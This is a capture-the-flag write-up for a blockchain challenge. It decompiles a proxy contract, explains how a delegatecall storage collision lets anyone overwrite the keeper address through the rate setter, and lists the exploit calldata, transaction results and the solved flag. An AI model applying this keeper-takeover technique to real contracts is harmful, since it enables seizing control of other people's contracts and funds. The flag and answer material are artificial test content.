# Whose Name Is On The Stall — Analysis

## Challenge Overview
- **Category:** Blockchain
- **Instance URL:** `https://proxybazaar-a6e22a3c4f0d.inst.mock.ductf.com`
- **Chain ID:** 31337
- **RPC:** `https://proxybazaar-a6e22a3c4f0d.inst.mock.ductf.com/rpc`
- **Player Address:** `0x70997970C51812dc3A010C7d01b50e0d17dc79C8`
- **Player Private Key:** `0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d`
- **ProxyBazaar Contract:** `0xe7f1725e7734ce288f8367e1bb143e90bb3f0512`
- **RateModule Contract:** `0x5fbdb2315678afecb367f032d93f642f64180aa3`
- **Goal:** Capture the stall. Once captured, retrieve the flag from `/flag`.

## Description Hints
> A money-changer's stall on the Buriganga keeps two things side by side: who holds the stall, and the day's posted rate. The keeper swaps the pricing slip as the market moves, and anyone may nudge the posted rate.
> Watch where the new rate gets written down; the keeper's own seat is closer than it looks. The stall lets only its keeper pocket the day's takings, guarded tighter than the last singara in a gonoroom at midnight.
> Pocket them.

---

## Technical Decompilation & Reverse Engineering

### 1. Contract Layout & Disassembly
#### ProxyBazaar (`0xe7f1725e7734ce288f8367e1bb143e90bb3f0512`)
- **Storage Layout:**
  - `Slot 0`: `address public keeper;` (initial value: `0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266`)
  - `Slot 1`:
    - `bytes 0..19`: `address public module;` (pointing to `0x5fbdb2315678afecb367f032d93f642f64180aa3`)
    - `byte 20` (bit offset 160): `bool public captured;` (initial value: `false`)
- **Functions:**
  - `0x2bfc8be5`: `captured()` $\rightarrow$ returns bool (`slot 1 >> 160 & 0xff`)
  - `0xaced1661`: `keeper()` $\rightarrow$ returns address (`slot 0`)
  - `0xb86d5298`: `module()` $\rightarrow$ returns address (`slot 1 & 0x00...ffff`)
  - `0xbecda0ea`: `tune(uint256 newRate)` $\rightarrow$ performs `delegatecall` to `module` with calldata `abi.encodeWithSelector(0x34fcf437, newRate)` (`setRate(uint256)`). Reverts with `"tune failed"` if the call fails.
  - `0xd4a3e9d7`: `capture()` $\rightarrow$ verifies `require(msg.sender == keeper, "not the keeper")`. If true, sets `captured = true` (sets bit 160 of slot 1 to 1).

#### RateModule (`0x5fbdb2315678afecb367f032d93f642f64180aa3`)
- **Storage Layout:**
  - `Slot 0`: `uint256 public rate;`
- **Functions:**
  - `0x2c4e722e`: `rate()` $\rightarrow$ returns uint256 (`slot 0`)
  - `0x34fcf437`: `setRate(uint256 _rate)` $\rightarrow$ executes `sstore(0, _rate)`

---

## Vulnerability Analysis: Unaligned Delegatecall Storage Collision

When `ProxyBazaar.tune(uint256 newRate)` executes, it uses EVM `DELEGATECALL` (`0xf4`) to execute `RateModule.setRate(newRate)`:
```solidity
(bool success, ) = module.delegatecall(
    abi.encodeWithSelector(RateModule.setRate.selector, newRate)
);
require(success, "tune failed");
```
Because `delegatecall` preserves the caller's context, the storage operations inside `RateModule.setRate` modify the storage of `ProxyBazaar`:
```solidity
// RateModule.sol
function setRate(uint256 _rate) external {
    rate = _rate; // Sstore to slot 0
}
```
In `ProxyBazaar`, `slot 0` contains `keeper`:
```solidity
// ProxyBazaar.sol
address public keeper; // Slot 0
```
This causes an unaligned storage collision: updating the "rate" via `tune` directly overwrites `keeper` with the passed `uint256` value.

---

## Exploitation Sequence

1. **Transaction 1: Overwrite Keeper**
   - Target: `ProxyBazaar.tune(uint256(uint160(playerAddress)))`
   - Calldata: `0xbecda0ea` + `00000000000000000000000070997970c51812dc3a010c7d01b50e0d17dc79c8`
   - Tx Hash: `0x673b4aacec32aafc4b04b4ad218cae6e946d570087a173b04dd5e8c90564cdc5`
   - Block: `3` (Status: `0x1` Success)
   - Result: `ProxyBazaar` storage `slot 0` updated to `0x70997970C51812dc3A010C7d01b50e0d17dc79C8`.

2. **Transaction 2: Trigger Capture**
   - Target: `ProxyBazaar.capture()`
   - Calldata: `0xd4a3e9d7`
   - Tx Hash: `0x88d84eba94d63eb45616cdc51690834e130ff15e31c4341490ea6f386338de3e`
   - Block: `4` (Status: `0x1` Success)
   - Result: `ProxyBazaar` storage `slot 1` updated to `0x0000000000000000000000015fbdb2315678afecb367f032d93f642f64180aa3` (`captured = true`).

3. **Flag Retrieval**
   - Endpoint: `GET https://proxybazaar-a6e22a3c4f0d.inst.mock.ductf.com/flag`
   - Response:
     ```json
     {"flag": "DUCTF{wH03veR_repe65_th3_r473_B3coMes_tHe_ke3P3R_of_7he_Buri64N6a_st41l}"}
     ```

## Solved Flag
`DUCTF{wH03veR_repe65_th3_r473_B3coMes_tHe_ke3P3R_of_7he_Buri64N6a_st41l}`

